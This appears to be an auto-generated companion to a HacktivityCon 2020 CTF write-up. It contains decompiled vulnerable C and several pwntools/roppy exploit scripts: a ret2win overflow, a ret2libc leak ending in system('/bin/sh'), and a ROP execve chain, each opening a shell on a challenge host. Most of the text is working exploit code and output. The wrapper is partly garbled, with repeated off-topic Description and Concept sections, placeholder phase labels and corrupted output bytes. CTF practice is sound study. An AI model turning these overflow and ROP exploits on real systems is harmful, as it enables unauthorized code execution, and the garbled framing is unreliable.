# Pancake

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-94DBCA938C6A3984`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/CTFs/HacktivityCon_2020/readme.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/HacktivityCon_2020/readme.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF Collection
**Difficulty:** 

## Description

I played this CTF mainly because I was chilling out and wanted to try out some challenges from the CTF. I managed to do the every pwn challenge except space one which was heap and the exploitation mechanism of it belongs to GLIBC 2.27 and I am only familiar with GLIBC 2.24 at the moment, but I know what to do this week,

## Concept

I played this CTF mainly because I was chilling out and wanted to try out some challenges from the CTF. I managed to do the every pwn challenge except space one which was heap and the exploitation mechanism of it belongs to GLIBC 2.27 and I am only familiar with GLIBC 2.24 at the moment, but I know what to do this week,

## Objective

Reproduce the documented solution for Pancake and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
undefined8 main(void)

{
  char desired_pancakes_str [128];
  int desired_pancakes;
  int tick_2;
  int tick_1;
  int tick_0;
  
  desired_pancakes = 0;
  setvbuf(stdout,(char *)0x0,2,0);
  setvbuf(stderr,(char *)0x0,2,0);
  setvbuf(stdin,(char *)0x0,2,0);
  puts("Welcome to the pancake stacker!");
  puts("How many pancakes do you want?");
  gets(desired_pancakes_str); /* Vulnerable */

  -- snip --
  return 0;
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```py
from roppy import *

elf = ELF("pancake")
p = process("./binary")

payload = b"A"*152
payload += p64(elf.function('secret_recipe'))
p.sendline(payload)

# FLAG:  <REDACTED_FLAG>

p.interactive()
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```c
int build()
{
  char src; // [esp+0h] [ebp-1C8h]
  char v2; // [esp+40h] [ebp-188h]
  char v3; // [esp+80h] [ebp-148h]
  char s[264]; // [esp+C0h] [ebp-108h]

  memset(s, 0, 0x100u);
  puts("Insert the protocol:");
  getInput(&src);
  puts("Insert the domain:");
  getInput(&v2);
  puts("Insert the path:");
  getInput(&v3);
  strcat(s, &src);
  *(_DWORD *)&s[strlen(s)] = 3092282;
  strcat(s, &v2);
  *(_WORD *)&s[strlen(s)] = 47;
  strcat(s, &v3);
  puts("Result:");
  return puts(s);
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```py
from roppy import *

p = remote("jh2i.com", 50017)

elf = ELF("almost")
libc = ELF("libc6-i386_2.27-3ubuntu1.2_amd64.so")

def protocol():
    p.sendlineafter(":\n", "A"*64)

def domain():
    p.sendlineafter(":\n", "B"*64)

def path(payload):
    payload = payload.ljust(63, b"c")
    p.sendlineafter(":\n", payload)

protocol()
domain()

payload = b"A"*10
payload += p32(elf.plt("puts"))      # function 
payload += p32(elf.function("main")) # return address
payload += p32(elf.got("puts"))      # arg1

path(payload)

p.recvline()
p.recvline()
leak = u32(p.recv(4))
log.info("puts@GOT:   0x%x" %(leak))
libc.address = leak - libc.function("puts")

protocol()
domain()

payload = b"A"*10
payload += p32(libc.function("system"))
payload += p32(0xdeadbeef)

payload += p32(libc.search(b"/bin/sh\x00"))

path(payload)

p.interactive()
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** 0 [07:43:53] vagrant@oracle(oracle) pwn> python3 almost.py 
[+] Opening connection to jh2i.com on port 50017: Done
[*] Analyzing /home/vagrant/CTFs/hacktivity/pwn/almost
[*] Analyzing /home/vagrant/CTFs/hacktivity/pwn/libc6-i386_2.27-3ubuntu1.2_amd64.so
[*] puts@GOT:   0xf7d8b3d0
[*] Switching to interactive mode
Result:
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBAAAAAAAAAA\x80��ﾭޏ���ccccccccccccccccccccccccccccccccccccccccc://BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBAAAAAAAAAA\x80��ﾭޏ���ccccccccccccccccccccccccccccccccccccccccc/ls
almost    almost.c  flag.txt
$ cat flag.txt
<REDACTED_FLAG>$ 
$ 
[*] Interrupted
[*] Closed connection to jh2i.com port 50017

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```py
from roppy import *

p = remote("jh2i.com", 50002)

# <REDACTED_FLAG>

pop_rdi = p64(0x40187a)
syscall = p64(0x40eda4)
pop_rdx = p64(0x40177f)
pop_rsi = p64(0x407aae)
pop_rax = p64(0x43f8d7)
bss     = p64(0x4ae310)

payload = b"a"*264

# The read syscall
payload += pop_rdi   
payload += p64(0)
payload += pop_rsi
payload += bss
payload += pop_rdx
payload += p64(0x8)
payload += pop_rax
payload += p64(0x0)
payload += syscall

# The execve syscall payload: execve(bss, 0, 0)

payload += pop_rdi
payload += bss
payload += pop_rsi
payload += p64(0x0)
payload += pop_rdx
payload += p64(0x0)
payload += pop_rax
payload += p64(59)
payload += syscall

p.recvline()
p.sendline(payload)

# Sedding `/bin/sh` and then the execve syscall will 
p.sendline("/bin/sh\x00")

p.interactive()
```

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/CTFs/HacktivityCon_2020/readme.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/HacktivityCon_2020/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
